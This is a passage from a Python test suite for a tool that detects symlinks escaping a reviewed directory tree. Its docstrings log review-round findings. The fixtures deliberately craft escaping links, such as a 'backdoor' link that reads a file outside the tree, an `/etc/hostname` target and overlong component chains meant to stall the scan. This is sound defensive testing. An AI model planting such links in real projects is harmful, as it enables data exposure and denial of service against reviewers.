    so asking about `/net/host/x` triggers the autofs mount whatever the question
    was — `l -> /net/host/x/../y` needs no symlinked component at all, and the
    target controls it by appending `/x/..` to an escaping link (F8). The same
    loop in `_dangling_escapes` did it for every prefix. And the round-26 guard
    stopped `lstat`s made *after* a popped component was found to be a link,
    while `out/f/../../../y` pops `f` first, so `<root>/out/f` — reached
    *through* `out` — had already been asked about before `out` itself was
    looked at (F7).

    **`lstat` is recorded here and only `stat` was**, which is how all three
    stood while every row of the test above passed: `up`, `absolute` and
    `trailing` pop the root or its own ancestors, so the prefix `lstat`s they
    triggered were on paths we may touch, and nothing watched them anyway.
    """
    root = tmp_path / "tree"
    try:
        (root / "sub").mkdir(parents=True)
        (tmp_path / "outside.txt").write_text("x\n", encoding="utf-8")
        (root / "up").symlink_to("../outside.txt")
        (root / "out").symlink_to("../outdir")
        far = tmp_path / "far"
        (far / "x").mkdir(parents=True)
        (root / "away").symlink_to(far / "x" / ".." / "y")
        (root / "viaprefix").symlink_to("out/f/../../../y")
        closed = root / "closed"
        closed.mkdir()
        (closed / "sub").mkdir()
        closed.chmod(0o000)
        (root / "viaclosed").symlink_to("closed/sub/../../../outside.txt")
        (root / "ghostaway").symlink_to("nowhere/../../outside.txt")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    monkeypatch = pytest.MonkeyPatch()
    try:
        statted, lstatted = _record_filesystem_questions(monkeypatch)

        # Text naming a path outside the tree, answered without anything out
        # there being asked about — by `stat` or by `lstat`. `ghostaway` is the
        # dangling route: the pre-check declines on the absent in-root
        # component, so it is the one input that reaches `_dangling_escapes`
        # with an outside prefix still to come. Nothing tells the two apart by
        # their answer — both say "escaping" — so only the recorded calls do.
        for name in ("away", "viaprefix", "ghostaway"):
            statted.clear()
            lstatted.clear()
            assert inventory._escapes(root, root / name) is True, name
            touched = set(statted) | set(lstatted)
            names = tuple(n.parts for n in _root_names(root))
            assert not any(_prefix_role(names, p.parts) == "away" for p in touched), (  # type: ignore[arg-type]
                f"{name} reached outside the tree: {sorted(touched)}"
            )

        # F7's own case, stated precisely: `<root>/out` may be `lstat`ed — it is
        # inside the tree and `lstat` answers about its name — but `<root>/out/f`
        # may not, because reaching it goes through the link.
        lstatted.clear()
        assert inventory._escapes(root, root / "viaprefix") is True
        assert root / "out" / "f" not in lstatted, lstatted

        # Nothing at or above the root is `lstat`ed. The root's parentage is not
        # the target's doing, and testing it would make every link under a root
        # in a symlinked `/tmp` decline — which is what `_inside_root` exists to
        # keep from being read as a finding.
        lstatted.clear()
        assert inventory._escapes(root, root / "up") is True
        assert not any(root.is_relative_to(p) for p in lstatted), lstatted

        # A prefix inside the tree that cannot be `lstat`ed: unknown is not
        # "not a link", so the text declines and the resolver is asked — which
        # is observable as the link itself being `stat`ed.
        #
        # **This row alone needs `closed` to be closed** (external review,
        # 2026-12-29 F9, after its first version skipped the whole test). Root
        # searches a `0o000` directory, so the prefix is readable, `viaclosed`
        # resolves and the row answers a different question — a false failure
        # about the environment. Every assertion above is independent of file
        # modes and was measured to pass without this guard, so the guard is
        # here rather than at the top: a root user keeps the checks that the
        # walk never touches anything outside the tree, and loses only the one
        # that cannot mean anything for them.
        #
        # A probe and not `os.geteuid() == 0`, which is the idiom the
        # unreadable-file tests already use and the stronger question — it also
        # answers for `CAP_DAC_OVERRIDE` short of full root, and for a
        # filesystem that does not enforce modes at all. The mode is restored on
        # the skip branch itself; the `finally` is not reached from there, and
        # an earlier version of this comment claimed it was (F8).
        try:
            (closed / "sub").stat()
        except PermissionError:
            statted.clear()
            assert inventory._escapes(root, root / "viaclosed") is True
            assert root / "viaclosed" in statted, "an unreadable prefix must not answer by itself"
        else:  # pragma: no cover - this user searches an unsearchable directory
            closed.chmod(0o700)
            pytest.skip("this user ignores directory modes, so `closed` is not unsearchable")

    finally:
        monkeypatch.undo()
        closed.chmod(0o755)


def test_text_leaving_the_tree_is_answered_outside_even_when_it_comes_back(
    tmp_path: Path,
) -> None:
    """Round 28, F10: text that leaves the tree and returns, with no symlink
    anywhere on it. `roundtrip -> ../sib/../tree/real.txt`, with `sib` an
    ordinary directory beside the root: the kernel lands inside and so does the
    collapsed text, and it is still answered *outside*. Review met that as an
    apparent new breach, because the earlier wording of the accepted cost named
    a mechanism — "each popped component is `lstat`ed" — instead of the rule, and
    covered only the shape that goes through a link.

    **The second row is why the cost is forced rather than merely accepted**, and
    it is the one this test exists for. `backdoor -> ../awaylink/../tree/real.txt`
    has the same lexical landing, `<root>/real.txt`, while the kernel goes through
    `awaylink` and reads a *different* file outside the tree. The obvious
    refinement — skip the outside prefix without touching it, then compare the
    landing — fixes `roundtrip` and **loses `backdoor`**, and separating the two
    means asking whether `<parent>/awaylink` is a link, which is the one thing we
    may not do. So a test asserting only `roundtrip` would be satisfied by the
    design that loses an escape: pinning `backdoor` pins the reason, not the
    symptom.

    **`awaylink` must point somewhere whose parent is not the root's**, and the
    first version of this fixture pointed it straight at a sibling directory —
    so the kernel's `..` came back to `<tmp>` and `tree/real.txt` from there was
    the file inside the root. The row asserted `True` and passed, while
    demonstrating nothing: the docstring's claim that the kernel leaves the tree
    was false of the fixture written to show it, and review caught it by tracing
    the resolution (round 29, F17). `elsewhere/deep` is a parent deeper than the
    root's, so the kernel genuinely ends up at `<tmp>/elsewhere/tree/real.txt` —
    and the assertion below now says that in the kernel's own terms rather than
    leaving it to the prose.
    """
    root = tmp_path / "tree"
    try:
        root.mkdir()
        (tmp_path / "sib").mkdir()
        (root / "real.txt").write_text("in\n", encoding="utf-8")
        (root / "roundtrip").symlink_to("../sib/../tree/real.txt")
        outside = tmp_path / "elsewhere"
        (outside / "deep").mkdir(parents=True)
        (outside / "tree").mkdir()
        (outside / "tree" / "real.txt").write_text("elsewhere\n", encoding="utf-8")
        (tmp_path / "awaylink").symlink_to(outside / "deep", target_is_directory=True)
        (root / "backdoor").symlink_to("../awaylink/../tree/real.txt")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    # The cost, stated as the kernel sees it: this link reads fine.
    assert (root / "roundtrip").read_text(encoding="utf-8") == "in\n"
    assert (root / "roundtrip").resolve().is_relative_to(root.resolve())
    assert inventory._escapes(root, root / "roundtrip") is True

    # And the escape, stated the same way — the kernel reads a different file,
    # outside the tree, from text that lands inside.
    assert (root / "backdoor").read_text(encoding="utf-8") == "elsewhere\n"
    assert not (root / "backdoor").resolve().is_relative_to(root.resolve())
    assert inventory._escapes(root, root / "backdoor") is True


def test_a_link_with_many_components_does_not_cost_work_per_component(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Rounds 32 and 33, F24: a target could stall the review by writing one
    file. Three separate per-prefix costs, each quadratic in the *number of
    components* of a link's text: `root.resolve()` (a `realpath`, one syscall
    per component), `Path.is_relative_to` (which rebuilds each path's parents),
    and an `lstat` on every later prefix of a target already known to be
    missing. One dangling link of 1,000 components cost 1.8 seconds and ten cost
    17.8; the same 2 KiB written as 48 long components cost 0.002, which is why
    the first fix measured as sufficient and was not.

    **The shape is the assertion's whole point.** The round-32 test used 48
    components of 40 characters and passed with the defect present, because
    `resolve` is called once per *link* either way. So this one uses 1,000
    one-character components and counts the two things that grew with depth —
    `lstat` calls and `is_relative_to` calls — rather than wall time, which
    answers about one machine under one load.

    **Two rows, because the skip only covers one of them.** `long` names
    components that do not exist, so the first missing prefix ends the asking;
    `deep` names 300 directories the target *ships*, where nothing is skipped and
    every prefix is reached. The first bound recorded here came from the missing
    case alone and was therefore false of a tree a target can simply create —
    1,900 such directories cost 2.0 seconds for one link and 7.9 for five, now
    0.49 and 0.87 (round 34, F24 and F26). 300 is enough to catch a regression
    without putting seconds into every test run.

    **`Path` constructions, not just `Path.lstat` calls, and that distinction is
    the round-35 correction.** Counting the syscall saw a build only where
    `.lstat()` was called on the object, so the per-prefix build could be put
    back inside `_collapsed` or `_as_text` with every assertion still holding —
    18 times slower and green. Counted per `_escapes` call the figures are 9
    against 924 and 311, and the 9 is constant at any depth, which is the
    property being pinned.

    **Counted below the root, because the root's own depth is not the target's
    doing.** `root.resolve()` costs about three `lstat`s per level of wherever
    the test's temporary directory happens to sit, so a whole-walk limit failed
    on correct code at a root ten levels deep and passed at nine (round 35, F29).

    The kernel caps a symlink target at `PATH_MAX`, so ~2,047 one-character
    components is the most a target can write per link.
    """
    root = tmp_path / "tree"
    root.mkdir()
    here = root
    for _ in range(300):
        here = here / "a"
        here.mkdir()
    shipped = "/".join(["a"] * 300)
    try:
        (root / "short").symlink_to("nowhere/missing")
        # `z`, not `a`: the shipped directories below are `a`, and a `long`
        # spelled with them would walk the same 300 real components and count
        # twice over — which is correct behaviour reading as a regression.
        (root / "long").symlink_to("{}/missing".format("/".join(["z"] * 1000)))
        (root / "deep").symlink_to(f"{shipped}/missing")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    # The walk still answers, and the counting below is scoped to one `_escapes`
    # call per link rather than to the walk, so the numbers say what this code
    # asked rather than what the fixture and the resolver added around it.
    assert {e.path for e in inventory.walk(root)} == {"deep", "long", "short"}

    built = [0]
    os_lstats: list[str] = []
    relative: list[Path] = []
    real_init, real_os_lstat = PurePath.__init__, os.lstat
    real_relative = Path.is_relative_to

    # **`PurePath.__init__` only takes the segments from 3.12.** Before that
    # `__new__` did the parsing and `__init__` is `object.__init__`, which
    # accepts nothing beside the instance — so forwarding the segments raises
    # `TypeError` on *every* `Path` built while the patch is live. Measured on
    # 3.11.13, 3.12 and 3.14 rather than read off a changelog.
    #
    # It surfaced as a pytest `INTERNALERROR` and not as a failure, because the
    # patch is still installed while pytest formats the report and its own
    # `Path(...)` calls raise in turn — so the gate said "gate failed" with no
    # test named. Worth knowing before the next patch of a dunder: the blast
    # radius is the whole interpreter, not the function under test.
    #
    # **KNOWN LIMIT, and it is a class rather than a case: on 3.11 this counts
    # only an explicit `Path(...)`.** `/`, `joinpath` and `.parents` build
    # through `_from_parsed_parts`, which never reaches `__init__` there, so
    # `list(p.parents)` counts 0 on 3.11 against 2 from 3.12. Three per-prefix
    # builds with the base `Path` hoisted out of the loop — `BASE / join(...)`,
    # `BASE.joinpath(*...)`, and `.parents` per prefix — **pass here on 3.11
    # with every assertion below holding**, including `relative == []`, and
    # redden on 3.12 and 3.14. A `cur = cur / part` loop in `_collapsed` is an
    # ordinary way to write exactly that, so what pins this rule on 3.11 is the
    # 3.12+ CI legs and not this test. Counting `_from_parsed_parts` as well is
    # not portable: different signature on 3.11, and it double-counts from 3.12.
    #
    # Stated because the ledger first claimed the opposite (item 35, round 2
    # F1): one mutation was measured, `str(Path(*prefix))`, which carries the
    # one construction 3.11 *does* see.
    takes_segments = real_init is not object.__init__

    def counting_init(self: PurePath, *a: object, **k: object) -> None:
        built[0] += 1
        if takes_segments:
            real_init(self, *a, **k)  # type: ignore[arg-type]
        else:
            real_init(self)

    def counting_os_lstat(path: object, *a: object, **k: object) -> os.stat_result:
        os_lstats.append(str(path))
        return real_os_lstat(path, *a, **k)  # type: ignore[arg-type]

    def counting_relative(self: Path, *a: object, **k: object) -> bool:
        relative.append(self)
        return real_relative(self, *a, **k)  # type: ignore[arg-type]

    monkeypatch.setattr(PurePath, "__init__", counting_init)
    monkeypatch.setattr(os, "lstat", counting_os_lstat)
    monkeypatch.setattr(Path, "is_relative_to", counting_relative)
    for name in ("deep", "long", "short"):
        built[0] = 0
        os_lstats.clear()
        relative.clear()
        assert inventory._escapes(root, root / name) is False

        # **Constant per link, whatever its depth.** 9 here; a per-prefix build
        # in `_collapsed` gives 924 for `deep` and one in `_as_text` 311, both
        # with every earlier assertion holding, which is how the claim that each
        # fix was pinned came to be false when it was written.
        assert built[0] <= 20, (name, built[0])
        # `deep` ships 300 directories, so its prefixes are reached — once each,
        # not once per loop: two passes over them was the cost that survived two
        # fixes, and dropping the index handoff puts this at 602. Counted below
        # the root only, so the root's own depth does not enter it.
        below = [p for p in os_lstats if p.startswith(f"{root}{os.sep}")]
        assert len(below) <= 310, (name, len(below))
        # Both prefix loops and `_inside_root` compare component tuples now, so
        # nothing here reaches `is_relative_to` at all — that method iterates
        # `self.parents`, building a `Path` per level, which was 101 of the 110
        # constructions in a 100-component call.
        assert relative == [], (name, [str(c) for c in relative])

    # 300 levels is under `shutil.rmtree`'s limit today and this is here anyway,
    # because the depth is a constant someone will raise: see `_remove_deep`.
    monkeypatch.undo()
    _remove_deep(root, here)
    _assert_removed(root, here)


def test_a_doubled_leading_slash_names_the_same_tree(tmp_path: Path) -> None:
    """Round 35, F28: `Path` keeps a leading `//` as a *distinct* anchor, while
    Linux opens the same file through either — so `//<root>/real.txt` matched no
    prefix of the root, came back `away`, and an ordinary in-root link was
    reported as an escape.

    **`STACK.md` §5's accepted over-report does not cover this**, which is why it
    is a defect rather than a cost: that one is about text which genuinely leaves
    the tree and cannot be confirmed without touching something outside. This
    text never leaves, and the kernel agrees — the assertions below read the file
    through the link to say so, rather than trusting the tool's own answer.
    """
    root = tmp_path / "tree"
    root.mkdir()
    (root / "real.txt").write_text("in\n")
    try:
        (root / "doubled").symlink_to(f"/{root}/real.txt")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    # The text really does start with two slashes, and really does open the file.
    assert (root / "doubled").readlink().parts[0] == "//"
    assert (root / "doubled").read_text() == "in\n"
    assert inventory._escapes(root, root / "doubled") is False


def test_text_crossing_an_in_root_symlink_declines_rather_than_answering(
    tmp_path: Path,
) -> None:
    """Round 25, F2, pinned in round 33: the branch that makes the lexical
    pre-check *sound* had no test, and five rounds of mutation reported it as
    caught because the mutation itself no longer applied — a false green hiding
    behind a stale pattern, which is this branch's instrument defect in its
    quietest form.

    `d -> sub/deep/dir` is an ordinary in-root symlink; `l -> d/../../real.txt`
    collapses, by text alone, to a path *above* the root, while the kernel
    continues from `d`'s destination and lands at `<root>/sub/real.txt`, inside.
    Text that crosses an in-root symlink therefore cannot say where the link
    leads, and the pre-check declines so the resolver answers. Without that, the
    collapse is taken at face value and an ordinary in-root link is reported as
    escaping — a false claim about the target, in the direction that costs a
    reader their trust rather than the direction that costs a paragraph.
    """
    root = tmp_path / "tree"
    try:
        (root / "sub" / "deep" / "dir").mkdir(parents=True)
        (root / "sub" / "real.txt").write_text("in\n", encoding="utf-8")
        (root / "d").symlink_to("sub/deep/dir", target_is_directory=True)
        (root / "l").symlink_to("d/../../real.txt")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    link = root / "l"
    target = link.parent / link.readlink()
    names = inventory._root_names(root)

    # The collapse alone puts it outside; crossing `d` is what withdraws that.
    assert inventory._collapsed(target)[1] == (tmp_path / "real.txt")
    checked: list[int] = []
    assert inventory._lexically_outside(names, root, target, checked) is False
    # And it reports where it stopped: at `d`, the first prefix it could not
    # answer for, so the dangling loop starts there rather than after it.
    assert checked == [inventory._collapsed(target)[0].index(("/", *(root / "d").parts[1:]))]
    # And the kernel agrees with the resolver rather than with the text.
    assert link.read_text(encoding="utf-8") == "in\n"
    assert inventory._escapes(root, link) is False


def test_a_root_under_a_symlink_does_not_make_its_own_files_escape(tmp_path: Path) -> None:
    """Why the lexical test compares against *two* spellings of the root.

    A root reached through a symlinked ancestor has two names: the one the
    caller gave and the one it resolves to. On a machine where `/tmp` links to
    `/private/tmp` — macOS, which `ci.yml` builds on — text naming `/tmp/...` is
    inside a root resolving to `/private/tmp/...`, and comparing against the
    resolved name alone calls it outside. That is a candidate manufactured out
    of the reviewer's own filesystem layout rather than out of the target, and
    it is the direction a safe polarity makes easy to miss: the finding is
    *extra*, so nothing goes quiet and nothing goes red.

    Measured as a mutation: with the comparison reduced to `root.resolve()`
    alone, the link below flips to escaping while every other symlink assertion
    in this file stays green.
    """
    real = tmp_path / "real"
    (real / "pkg").mkdir(parents=True)
    (real / "pkg" / "app.py").write_text("x = 1\n", encoding="utf-8")
    try:
        (tmp_path / "via").symlink_to(real, target_is_directory=True)
        (real / "near").symlink_to("pkg/app.py")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    through = tmp_path / "via"
    assert inventory._escapes(through, through / "near") is False
    # And the other spelling, which is why *both* comparisons are there rather
    # than whichever one happens to pass: a link naming the root's **resolved**
    # location by absolute path, while the caller passed the symlinked one.
    # Dropping `root.resolve()` from the comparison flips this to escaping and
    # leaves the assertion above green, so each comparison answers a case the
    # other does not — measured, after a mutation caught neither.
    try:
        (real / "byreal").symlink_to(real / "pkg" / "app.py")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")
    assert inventory._escapes(through, through / "byreal") is False


def test_the_lexical_collapse_never_pops_past_the_filesystem_root() -> None:
    """A unit test, because the trees here do not distinguish it — not because no
    tree can, which the first version of this line claimed and review disproved
    (round 27, F3). A link made of surplus `../` steps, then the root's own
    absolute path without its leading slash, then a filename, lands inside with
    the guard and on a *relative* landing without it, which cannot compare as
    inside at all. The reason for a unit test is that the case is about the
    collapse and not about any tree: writing it as a fixture would put a 40-level
    `../` chain in a tmpdir to assert four lines of string handling.

    `..` is collapsed on the text, and text may name more parents than it has
    components. The guard keeps the anchor, so `/a/../../..` lands on `/`;
    without it the stack empties and the landing becomes `.`, which compares
    as outside every absolute root. **Every answer in this file is identical
    either way**, measured as a mutation adding zero failures: over-popping text
    is outside the root under both spellings, so the guard changes a verdict
    only when the root itself is `/`.

    So it is pinned here as the primitive's own contract rather than through a
    fixture built to make it look consequential. What would make this wrong is
    a caller that reviews `/`, which `cli.py` does not forbid; if one ever
    appears, the walk-level tests become the right place.

    **Writing it found a defect in a different clause**, which is the argument
    for unit-testing a primitive at all: the landing used to be read off the end
    of the prefix list, and text ending in `..` appends no prefix for the parent
    step, so `/a/../../..` answered `/a`. A landing short of the truth reads as
    *inside* and loses the candidate — the row below that ends in `..` is the
    one that catches it.
    """
    for text, landing in (
        ("/a/../../..", "/"),
        ("/a/b/../c", "/a/c"),
        ("/a/./b", "/a/b"),
        ("/a/b/sub/../..", "/a"),
    ):
        assert inventory._collapsed(Path(text))[1] == Path(landing), text
    # And it asks the filesystem nothing: a path naming no existing component
    # still collapses. The symlink question belongs to the callers, which know
    # the root and so can tell which prefixes are theirs to touch (round 27, F8).
    assert inventory._collapsed(Path("/a/b/.."))[1] == Path("/a")
    # The prefixes are the `lstat` sequence and stop at the deepest component
    # actually named, which is a different list and deliberately so.
    # Component tuples rather than `Path`s since round 33 (F24): building one
    # `Path` per prefix is quadratic in the length of a link's text.
    assert inventory._collapsed(Path("/a/b/.."))[0] == [("/", "a"), ("/", "a", "b")]


def test_a_relative_root_does_not_make_every_broken_link_escape(tmp_path: Path) -> None:
    """Found by sweeping decision 3's own change rather than reported.

    `_dangling_escapes` compared a collapsed path built from the link's text
    against `root.resolve()`. With a relative root the text stayed relative and
    the root was absolute, so `is_relative_to` was False for everything and
    **every dangling link read as escaping** — measured `True` for
    `plain -> missing.txt`, which is the exact false claim that function's
    docstring says it exists to avoid.

    `cli.py` resolves the target before `walk` sees it, so no command could
    reach this; a library caller or a test could. Recorded because "unreachable
    from the CLI today" is a fact about the callers, not about the function, and
    the collapse is now anchored so the comparison is absolute on both sides.
    """
    root = tmp_path / "tree"
    root.mkdir()
    (tmp_path / "outside.txt").write_text("out\n", encoding="utf-8")
    try:
        (root / "plain").symlink_to("missing.txt")
        (root / "up").symlink_to("../outside.txt")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    statted: list[Path] = []
    real_stat = Path.stat

    def recording(self: Path, **kwargs: object) -> object:
        statted.append(self)
        return real_stat(self, **kwargs)  # type: ignore[arg-type]

    monkeypatch = pytest.MonkeyPatch()
    try:
        monkeypatch.chdir(tmp_path)
        relative = Path("tree")
        assert inventory._escapes(relative, relative / "plain") is False
        # **Two mechanisms answer the relative root and either alone suffices
        # for the verdict**, which the mutation run showed by catching neither:
        # anchoring the collapsed text, and comparing against the root's own
        # collapsed spelling as well as its resolved one. What the anchor alone
        # decides is whether the *lexical* test gets there first — without it
        # the floor of `..` becomes the first component rather than the
        # filesystem root, the text reads as inside, and `_escapes` falls
        # through to the resolving path, which follows the link. So the anchor
        # is pinned by what is touched, not by the answer.
        monkeypatch.setattr(Path, "stat", recording)
        link = relative / "up"
        assert inventory._escapes(relative, link) is True
        assert link not in statted, f"a relative root must not reach the destination: {statted}"
    finally:
        monkeypatch.undo()


def test_a_dangling_target_is_answered_from_text_on_every_interpreter(tmp_path: Path) -> None:
    """Round 22, F82: the divergence survived one indirection further in, and the
    reviewer filed it UNEXECUTED because it could not read either standard
    library. Both interpreters are installed on the development machine, so it
    was measured — and the cause was not what the ledger had said.

    `ghost -> nowhere/../loop/../out/f.txt`, with `out -> ../outside`, resolves
    to `<root>/out/f.txt` on 3.12 and to `<outside>/f.txt` on 3.14, **raising on
    neither**. So "3.12 raises and 3.13 stopped raising" was true of a plain loop
    and false of this: 3.12 stops following symlinks after the missing component
    and 3.14 carries on. `os.path.realpath(strict=False)` agrees with its own
    version, so swapping it in fixes nothing.

    The answer therefore comes from the text: `..` resolved lexically, each
    component `lstat`ed as the path is built, and a component that is itself a
    symlink making the destination *unknown* rather than inside. The rows below
    are both directions, because the easy half — call everything unknown — would
    report every broken link in a tree as escaping, which is a false claim about
    each of them.
    """
    try:
        root = tmp_path / "tree"
        (root / "sub").mkdir(parents=True)
        outside = tmp_path / "outside"
        outside.mkdir()
        (outside / "f.txt").write_text("x\n", encoding="utf-8")
        (root / "loop").symlink_to("loop")
        (root / "out").symlink_to("../outside")
        # dangling, and its text passes through two symlinks
        (root / "ghost").symlink_to("nowhere/../loop/../out/f.txt")
        # dangling, inside, through nothing: broken is not escaping
        (root / "plain").symlink_to("sub/missing.txt")
        (root / "deep").symlink_to("sub/../sub/missing.txt")
        # dangling and plainly outside by text alone
        (root / "away").symlink_to("../outside/missing.txt")
        # dangling, outside, and reached by popping a component that is **not
        # there** — so the collapse cannot `lstat` it and the lexical pre-check
        # declines. Round 26, F5: routing the dangling answer through that same
        # pre-check turned "declined" into "inside", and prefixing any escaping
        # link with `nowhere/../` hid it. Nothing here resolves, so declining is
        # not an option: this is the one caller that must answer from the text.
        (root / "hidden").symlink_to("nowhere/../../outside/missing.txt")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    assert inventory._escapes(root, root / "ghost") is True
    assert inventory._escapes(root, root / "away") is True
    assert inventory._escapes(root, root / "hidden") is True
    assert inventory._escapes(root, root / "plain") is False
    assert inventory._escapes(root, root / "deep") is False


# One row per shape of PRD §7's `destination`, and the table is the contract:
# `(link name, link text, destination)`. Keyed on the text so a reader sees what
# produces each value, and ordered inside | unknown | outside.
#
# **The boolean cannot distinguish the last two**, which is the whole point of
# the field and was the gap in the check that preceded this test: comparing
# `(value != "inside")` against `escapes_root` passed `cross_up` while calling it
# `unknown`, when the kernel had in fact answered `outside` (M7 item 29, F10).
# So each row asserts the value itself, and the derivation is asserted beside it.
_DESTINATIONS: tuple[tuple[str, str, str], ...] = (
    ("docs/link", "../README.md", "inside"),
    ("comp_link", "comp", "inside"),
    # Broken is not escaping: the destination is absent, not concealed.
    ("plain_broken", "missing.txt", "inside"),
    ("broken_plain_comp", "nowhere/../comp/missing.txt", "inside"),
    # Every text-only answer *that the link escapes*, however plainly it points
    # away (`STACK.md` §5: "nothing reading such a candidate may present it as a
    # resolved fact"). The qualifier matters, and the two rows above are why: a
    # dangling link is answered from its text too, and stays `inside`.
    ("absolute", "/etc/hostname", "unknown"),
    ("really_out", "../sib", "unknown"),
    # §5's forced over-report: the text points away, the kernel lands inside.
    ("sib_shape", "../sib/../{root}/README.md", "unknown"),
    # *Never leaves*, not *lands inside* — this one lands inside and still
    # escapes, because the text left the tree on the way (round 38, F9).
    ("lands_inside_but_leaves", "../sib/../{root}/missing.txt", "unknown"),
    # Dangling *through a symlinked component*: the text cannot say where it goes.
    ("broken_symlinked_comp", "nowhere/../comp_link/missing.txt", "unknown"),
    ("loop", "loop", "unknown"),
    # The only route to `outside` is the resolver, so it needs an in-root
    # symlinked component: the text check declines there and the kernel answers.
    # Without these two rows `outside` would be a value nothing produces.
    ("through", "away/x", "outside"),
    ("cross_up", "comp_link/../../outside.txt", "outside"),
)


def test_destination_names_how_the_answer_was_reached(tmp_path: Path) -> None:
    """PRD §7's three-valued `destination`, one row per shape (ruling 8).

    `escapes_root` is asserted to be exactly `destination != "inside"` for every
    row, because the record carries both and the contract says one is derived
    from the other. Two functions computing them separately would be two places
    stating the same thing, so a disagreement here means they have come apart.
    """
    root = tmp_path / "tree"
    (root / "docs").mkdir(parents=True)
    (root / "comp").mkdir()
    (root / "README.md").write_text("x\n", encoding="utf-8")
    (tmp_path / "sib").mkdir()
    (tmp_path / "outside.txt").write_text("x\n", encoding="utf-8")
    outside = tmp_path / "outsidedir"
    outside.mkdir()
    (outside / "x").write_text("x\n", encoding="utf-8")
    try:
        (root / "comp_link").symlink_to("comp")
        (root / "away").symlink_to(outside)
        for name, text, _ in _DESTINATIONS:
            if name == "comp_link":
                continue
            (root / name).symlink_to(text.format(root=root.name))
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    for name, text, expected in _DESTINATIONS:
        link = root / name
        assert inventory._destination(root, link) == expected, (name, text)
        # The derivation, asserted rather than assumed.
        assert inventory._escapes(root, link) is (expected != "inside"), name

    # And the record carries what the function said, for every symlink the walk
    # produced — the entry builder resolves once and fills both fields from it.
    by_path = {entry.path: entry for entry in inventory.walk(root)}
    for name, _, expected in _DESTINATIONS:
        entry = by_path[name]
        assert entry.destination == expected, name
        assert entry.escapes_root is (expected != "inside"), name
    # A plain file has no destination at all: `None` says "not a symlink", which
    # is not one of the three values and must not be confused with `unknown`.
    assert by_path["README.md"].destination is None


def test_a_resolved_path_over_path_max_is_unknown_not_inside(tmp_path: Path) -> None:
    """A link the kernel follows happily, whose *resolved* path is too long to
    `stat` — and without the branch that catches it, an escape goes unrecorded.

    **`PATH_MAX` bounds each string handed to the kernel, not the expansion.**
    `d1` and `d2` are in-root links to directories 18 and 6 components deep,
    each component 200 bytes, so `out_deep -> d1/d2/e/x` is seven bytes of text
    that resolves to about 4,850. The kernel follows it without complaint —
    `_unresolvable(link)` and `_dangling` both say no — and then `resolve()`
    returns the whole string, which `stat` refuses with `ENAMETOOLONG`.

    The second link is the reason this matters rather than a curiosity. `e`
    points out of the tree, so the kernel reaches a file outside it; non-strict
    resolution keeps the unresolved tail as text, so the returned path tests
    `is_relative_to(root)`. With the destination check removed, that link is
    recorded `inside` / `escapes_root: false` and never becomes a candidate —
    a link leaving the tree, silently, which is the one thing `STACK.md` §5
    makes unconditional.

    **Built with `dir_fd` throughout, including the cleanup**, because every
    absolute path in this tree is longer than the limit: the components are
    short and only the whole is not, so each step is given a directory
    descriptor and a single name. Cleaned up for `_remove_deep`'s reason — a
    tree left behind breaks a *later* run — and removable here only by the same
    technique.

    Found by review after the comment on that branch had claimed nothing could
    reach it (M7 item 30). The claim came from one machine's failure to build a
    shape, written up as none existing.
    """
    segment = "a" * 200
    root = tmp_path / "tree"
    root.mkdir()
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "x").write_text("x\n", encoding="utf-8")

    def descend(fd: int, depth: int) -> list[int]:
        """Make `depth` nested directories, returning the descriptor of each."""
        opened = [fd]
        for _ in range(depth):
            os.mkdir(segment, dir_fd=opened[-1])
            opened.append(os.open(segment, os.O_RDONLY, dir_fd=opened[-1]))
        return opened

    opened: list[int] = []
    try:
        opened.append(os.open(root, os.O_RDONLY))
        try:
            os.symlink("/".join([segment] * 18), "d1", dir_fd=opened[0])
        except OSError:  # pragma: no cover - filesystem-dependent
            pytest.skip("filesystem does not support symlinks")
        opened += descend(opened[0], 18)[1:]
        os.symlink("/".join([segment] * 6), "d2", dir_fd=opened[-1])
        opened += descend(opened[-1], 6)[1:]
        deepest = opened[-1]
        os.close(os.open("f", os.O_CREAT | os.O_WRONLY, dir_fd=deepest))
        os.symlink(str(outside), "e", dir_fd=deepest)
        (root / "in_deep").symlink_to("d1/d2/f")
        (root / "out_deep").symlink_to("d1/d2/e/x")

        for name in ("in_deep", "out_deep"):
            link = root / name
            # The early checks do not fire: the kernel follows this link.
            assert inventory._unresolvable(link) is False, name
            assert inventory._dangling(link) is False, name
            resolved = link.resolve()
            assert len(str(resolved)) > 4096, name
            # And the resolved path tests *inside* the root, which is what makes
            # the destination check load-bearing rather than belt-and-braces.
            assert resolved.is_relative_to(root.resolve()), name
            assert inventory._destination(root, link) == "unknown", name
            assert inventory._escapes(root, link) is True, name
    finally:
        # Unwound from the bottom up, each step by descriptor and bare name.
        # Whatever is in a directory is removed rather than named: `d2` is a
        # symlink in the eighteenth of them, and a cleanup listing the leaves it
        # expected left that one behind and failed on a non-empty directory.
        # `scandir` rather than `listdir`, and not for style: PTH208 asks for
        # `Path.iterdir()`, which cannot be used here at all — the argument is a
        # descriptor rather than a path, and every absolute path in this tree is
        # past the limit, which is the whole subject of the test. `scandir`
        # takes the descriptor and needs no suppression.
        for index in range(len(opened) - 1, -1, -1):
            with os.scandir(opened[index]) as entries:
                leaves = [entry.name for entry in entries if entry.name != segment]
            for leaf in leaves:
                os.unlink(leaf, dir_fd=opened[index])
            os.close(opened[index])
            if index:
                os.rmdir(segment, dir_fd=opened[index - 1])
    assert list(root.iterdir()) == [], "the deep tree must not outlive this test"


def test_a_deep_tree_does_not_end_the_walk(tmp_path: Path) -> None:
    """M3.5 C2's class again, reintroduced by the traversal written to fix a
    different breach of the same rule and caught in review (round 26, F6).

